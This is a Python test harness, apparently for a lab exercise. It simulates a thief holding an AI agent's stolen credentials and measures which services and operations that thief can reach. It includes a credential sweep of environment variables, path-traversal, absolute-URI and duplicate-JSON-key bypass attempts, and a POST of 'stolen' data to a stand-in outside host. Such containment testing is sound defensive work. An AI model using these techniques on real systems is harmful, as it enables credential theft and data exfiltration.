"""Blast-radius probe for the UrbanCart escape room.

Plays an attacker who stole everything the insights agent holds. It runs in the agent's
network namespace with the agent's environment and mounts (see compose.yaml), so it reaches
exactly what the agent reaches. The attack is the same in both modes; only the result differs.

    probe.py baseline     measure, always exit 0
    probe.py contained    measure, exit 1 unless only the agent's own job is still possible
    probe.py tripwire     for the optional alarm: also checks that the door has sealed behind the
                          attack, so that even a freshly read credential no longer works
"""
from __future__ import annotations

import base64
import http.client
import json
import os
import socket
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass
from typing import Callable
from urllib.parse import urlsplit

TARGETS = {
    "orders-api": "http://orders-api:8000",
    "hr-api": "http://hr-api:8000",
    "suppliers-api": "http://suppliers-api:8000",
    "admin-api": "http://admin-api:8000",
    "support-agent": "http://support-agent:8000",
    "fileshare": "http://fileshare:8000",
    "mcp-gateway": "http://mcp-gateway:8090",
    "openshell-gateway": "http://openshell-gateway:8081",
    "internet": "http://internet-sink:8000",
    "broker": "http://broker:8000",
}
# Keys the attacker already walked away with in the baseline breach. Trying them again after
# containment checks that they were really revoked, not just removed from the agent.
OLD_KEYS = {"old shared service key": "lab-shared-svc-key", "old gateway token": "lab-gateway-token"}
NOT_SECRETS = {"GPG_KEY"}  # set by the python base image: a public release-signing key id
REPLAY_WAIT = 31  # seconds to wait before replaying a stolen credential that names no expiry

Check = Callable[[int | None, str], bool]


def has(marker: str) -> Check:
    return lambda status, text: status is not None and 200 <= status < 300 and marker in text


def tool_ran(name: str) -> Check:
    def check(status: int | None, text: str) -> bool:
        try:
            reply = json.loads(text)
        except ValueError:
            return False
        return status == 200 and reply.get("ok") is True and reply.get("tool") == name
    return check


def llm_answered(status: int | None, text: str) -> bool:
    """A completion, or offline the gateway's 503 llm_not_configured, which it sends only after
    it has accepted the caller's credential. Any other answer is a refusal or a broken route."""
    if status == 200:
        return '"choices"' in text
    return status == 503 and "llm_not_configured" in text


def tool(name: str) -> bytes:
    return json.dumps({"tool": name, "args": {}}).encode()


@dataclass(frozen=True)
class Op:
    asset: str
    what: str
    method: str
    path: str
    ok: Check
    needed: bool = False  # part of the agent's legitimate job
    body: bytes | None = None


OPS = [
    Op("orders-api", "read weekly sales summary", "GET", "/orders/summary", has("revenue_ils"), needed=True),
    Op("orders-api", "export customer PII", "GET", "/orders/export", has("CANARY-CUSTOMER-PII")),
    Op("hr-api", "read salaries", "GET", "/salaries", has("CANARY-PAYROLL")),
    Op("suppliers-api", "read supplier costs", "GET", "/costs", has("CANARY-SUPPLIER-COSTS")),
    Op("admin-api", "mint a non-expiring admin key", "POST", "/keys", has("CANARY-NEW-ADMIN-KEY")),
    Op("support-agent", "read another agent's memory", "GET", "/memory", has("CANARY-OTHER-AGENT-MEMORY")),
    Op("fileshare", "read the payroll file", "GET", "/files/finance/payroll-2026-q4.csv", has("CANARY-PAYROLL-FILE")),
    Op("fileshare", "overwrite the payroll file", "PUT", "/files/finance/payroll-2026-q4.csv",
       has("CANARY-FILE-OVERWRITTEN"), body=b'{"rows": "tampered"}'),
    Op("mcp-gateway", "call tool sales_summary", "POST", "/tools/call", tool_ran("sales_summary"),
       needed=True, body=tool("sales_summary")),
    Op("mcp-gateway", "call tool run_sql_query", "POST", "/tools/call", tool_ran("run_sql_query"),
       body=tool("run_sql_query")),
    Op("mcp-gateway", "call tool send_report_webhook", "POST", "/tools/call", tool_ran("send_report_webhook"),
       body=tool("send_report_webhook")),
    Op("mcp-gateway", "LLM call on the company's provider key", "POST", "/v1/chat/completions", llm_answered,
       needed=True, body=json.dumps({"messages": [{"role": "user", "content": "ping"}], "max_tokens": 1}).encode()),
    Op("openshell-gateway", "reach the sandbox control plane", "GET", "/healthz", has("")),
    Op("internet", "send data to an outside host", "POST", "/drop", has("CANARY-EXFIL-RECEIVED"),
       body=b'{"stolen": "data"}'),
]


def request(base: str, method: str, target: str, credential: str | None, body: bytes | None) -> tuple[int | None, str]:
    """One HTTP attempt. `target` goes on the request line exactly as given, so traversal and
    absolute-URI tricks arrive the way an attacker would send them."""
    url = urlsplit(base)
    conn = http.client.HTTPConnection(url.hostname, url.port or 80, timeout=4)
    headers = {"Content-Type": "application/json"}
    if credential:
        headers["Authorization"] = f"Bearer {credential}"
    try:
        conn.request(method, target, body=body, headers=headers)
        resp = conn.getresponse()
        return resp.status, resp.read(8192).decode(errors="replace")
    except (OSError, http.client.HTTPException):
        return None, ""
    finally:
        conn.close()


def explain(status: int | None, text: str) -> str:
    if status is None:
        return "unreachable"
    try:
        reply = json.loads(text)
        return f"{status} {reply.get('error') or ('tool_denied' if reply.get('denied') else '')}".strip()
    except (ValueError, AttributeError):
        return str(status)


def tcp_open(base: str) -> bool:
    url = urlsplit(base)
    try:
        with socket.create_connection((url.hostname, url.port or 80), timeout=2):
            return True
    except OSError:
        return False


def loot(env: dict[str, str]) -> dict[str, str]:
    """Everything credential-shaped the agent workload holds: its environment and its identity file."""
    words = ("KEY", "TOKEN", "SECRET", "PASSWORD")
    found = {name: value for name, value in env.items()
             if value and any(w in name for w in words) and not name.endswith("_FILE") and name not in NOT_SECRETS}
    path = env.get("IDENTITY_TOKEN_FILE", "")
    if path and os.path.exists(path):
        with open(path, encoding="ascii") as fh:
            found[path] = fh.read().strip()
    return found


def expiry(credential: str) -> int | None:
    """The `exp` claim if the credential is a claims token, else None: a static secret."""
    payload = credential.split(".")[0]
    try:
        return int(json.loads(base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4)))["exp"])
    except (ValueError, KeyError, TypeError):
        return None


def try_op(op: Op, creds: dict[str, str | None], reach: dict[str, bool], door: str | None) -> tuple[bool, str, int]:
    """Try every route with every credential.
    Returns (allowed, how it worked or why not, number of requests sent)."""
    base = TARGETS[op.asset]
    routes: list[tuple[str, str, str, bytes | None]] = []
    if reach[op.asset]:
        routes.append(("direct", base, op.path, op.body))
    if door:
        routes.append(("via door", door, op.path, op.body))
        if not op.needed:
            routes.append(("door + absolute URI", door, base + op.path, op.body))
            routes.append(("door + path traversal", door, "/orders/summary/../.." + op.path, op.body))
            if op.path == "/tools/call":  # hide the real tool behind an allowed one
                smuggled = b'{"tool": "sales_summary", ' + (op.body or b"{}")[1:]
                routes.append(("door + duplicate JSON key", door, op.path, smuggled))
    refused: dict[str, list[str]] = {} if reach[op.asset] else {"direct": ["unreachable"]}
    sent = 0
    for label, where, target, body in routes:
        for name, credential in creds.items():
            status, text = request(where, op.method, target, credential, body)
            sent += 1
            if op.ok(status, text):
                return True, f"{label}, {name}", sent
            answers = refused.setdefault("direct" if label == "direct" else "door", [])
            if (answer := explain(status, text)) not in answers:
                answers.append(answer)
    return False, "; ".join(f"{via}: {', '.join(answers)}" for via, answers in refused.items()), sent


def measure(env: dict[str, str], replay_wait: int | None = None,
            on_attack: Callable[[dict], None] | None = None, recheck: bool = False) -> dict:
    """Run the whole attack and return the findings. `on_attack` sees them before the replay wait.
    `recheck` adds a last step: the intruder, still inside, reads a fresh credential and retries."""
    stolen_at = int(time.time())
    stolen = loot(env)  # the snapshot the thief walks away with
    with ThreadPoolExecutor() as pool:
        reach = dict(zip(TARGETS, pool.map(tcp_open, TARGETS.values())))
    door = TARGETS["broker"] if reach["broker"] else None

    def creds(found: dict[str, str]) -> dict[str, str | None]:
        old = {name: key for name, key in OLD_KEYS.items() if key not in found.values()}
        return {"no credential": None, **found, **old}

    # While still inside the agent, the attacker reads whatever is current, as the agent does.
    tried = [(op, *try_op(op, creds(loot(env)), reach, door)) for op in OPS]

    expiries = [exp for exp in map(expiry, stolen.values()) if exp is not None]
    if replay_wait is None:
        replay_wait = max(1, max(expiries) - int(time.time()) + 2) if expiries else REPLAY_WAIT
    found = {
        "stolen": stolen,
        "stolen_at": stolen_at,
        "reach": reach,
        "results": [(op, ok, detail) for op, ok, detail, _ in tried],
        "replay_wait": replay_wait,
    }
    if on_attack:
        on_attack(found)
    time.sleep(replay_wait)
    *replay, replay_sent = try_op(OPS[0], creds(stolen), reach, door)  # the snapshot, not a fresh read

    allowed = [op for op, ok, _ in found["results"] if ok]
    found["replay"] = tuple(replay)
    found["summary"] = {
        "reachable_services": sum(reach.values()),
        "ops_allowed": len(allowed),
        "ops_total": len(OPS),
        "ops_needed_by_agent": sum(op.needed for op in OPS),
        "needed_ops_working": sum(op.needed for op in allowed),
        "excess_ops": sum(not op.needed for op in allowed),
        "static_secrets_in_agent": sum(expiry(value) is None for value in stolen.values()),
        "replay_works": replay[0],
        "requests_sent": sum(sent for *_, sent in tried) + replay_sent,
    }
    if recheck:
        *found["live"], live_sent = try_op(OPS[0], creds(loot(env)), reach, door)
        found["summary"]["live_intruder_works"] = found["live"][0]
        found["summary"]["requests_sent"] += live_sent
    return found


def report_attack(found: dict) -> None:
    """Sections 1-3, printed as soon as the attack is over and before the replay wait."""
    print("\n[1] What the thief finds inside the agent")
    for name, value in found["stolen"].items():
        exp = expiry(value)
        life = "static, never expires"
        if exp is not None:
            life = f"short-lived, expires {exp - found['stolen_at']}s after the theft"
        print(f"    {name:<24} {value[:6]}...  {life}")
    if not found["stolen"]:
        print("    nothing credential-shaped")

    print("\n[2] What the agent's network position can reach (TCP connect)")
    for name, is_open in found["reach"].items():
        print(f"    {name:<18} {'open' if is_open else 'closed'}")

    print("\n[3] What the thief can do from there")
    print("    Each operation is tried directly and through the broker (the door), with no credential,")
    print("    with every stolen one and with the old keys. Operations outside the agent's job are also")
    print("    sent as an absolute URI, with path traversal and, for tools, with a duplicate JSON key.")
    for op, ok, detail in found["results"]:
        job = "agent's job" if op.needed else ""
        print(f"    {'ALLOWED' if ok else 'BLOCKED'}  {op.asset:<18} {op.what:<40} {job:<12} {detail}")

    print(f"\n[4] The same stolen credentials, {found['replay_wait']}s later (waiting...)", flush=True)


def report_outcome(mode: str, found: dict) -> None:
    """The replay result and the numbers the before/after comparison is made of."""
    summary = found["summary"]
    ok, detail = found["replay"]
    print(f"    {'ALLOWED' if ok else 'BLOCKED'}  {OPS[0].asset:<18} {OPS[0].what:<40} {'':<12} {detail}")

    if "live" in found:
        ok, detail = found["live"]
        print("\n[5] The intruder is still inside and reads a fresh credential")
        print(f"    {'ALLOWED' if ok else 'BLOCKED'}  {OPS[0].asset:<18} {OPS[0].what:<40} {'':<12} {detail}")

    print(f"\nSUMMARY ({mode})")
    print(f"    services reachable from the agent's position : {summary['reachable_services']}")
    print(f"    operations the thief can perform              : {summary['ops_allowed']} of {summary['ops_total']}")
    needed = f"{summary['needed_ops_working']} of {summary['ops_needed_by_agent']}"
    print(f"      of which the agent's job needs              : {needed}")
    print(f"      excess blast radius                         : {summary['excess_ops']}")
    print(f"    static secrets found in the agent             : {summary['static_secrets_in_agent']}")
    print(f"    stolen credentials still work after the wait  : {'yes' if summary['replay_works'] else 'no'}")
    if "live_intruder_works" in summary:
        carries_on = "yes" if summary["live_intruder_works"] else "no"
        print(f"    a live intruder can carry on with a fresh one : {carries_on}")
    print(f"    requests the probe sent                       : {summary['requests_sent']}")
    print("BLAST_RADIUS " + json.dumps({"mode": mode, **summary}))


def contained(summary: dict) -> bool:
    """The escape room holds: the agent's job still works and nothing beyond it does."""
    return (summary["excess_ops"] == 0
            and summary["needed_ops_working"] == summary["ops_needed_by_agent"]
            and summary["static_secrets_in_agent"] == 0
            and not summary["replay_works"])


def sealed(summary: dict) -> bool:
    """The alarm worked: nothing beyond the job got through, and the door is shut behind the attack.
    The agent's own job stops too; that is the price of evicting a live intruder."""
    return (summary["excess_ops"] == 0
            and summary["static_secrets_in_agent"] == 0
            and not summary["replay_works"]
            and summary["live_intruder_works"] is False)


def main(argv: list[str]) -> int:
    if len(argv) != 2 or argv[1] not in ("baseline", "contained", "tripwire"):
        print(__doc__)  # `compose up` starts this service without arguments: nothing to do
        return 0
    mode = argv[1]
    TARGETS.update(json.loads(os.environ.get("PROBE_TARGETS", "{}")))  # for tests outside compose
    print(f"== UrbanCart blast-radius probe ({mode}) ==")
    print("Position: the insights agent's network namespace, holding its environment and mounts.")
    found = measure(dict(os.environ), on_attack=report_attack, recheck=mode == "tripwire")
    report_outcome(mode, found)
    if mode == "contained" and not contained(found["summary"]):
        print("FAIL: the stolen credential still reaches beyond the agent's job (or the job is broken).")
        return 1
    if mode == "tripwire" and not sealed(found["summary"]):
        print("FAIL: something beyond the agent's job got through, or the door did not seal.")
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
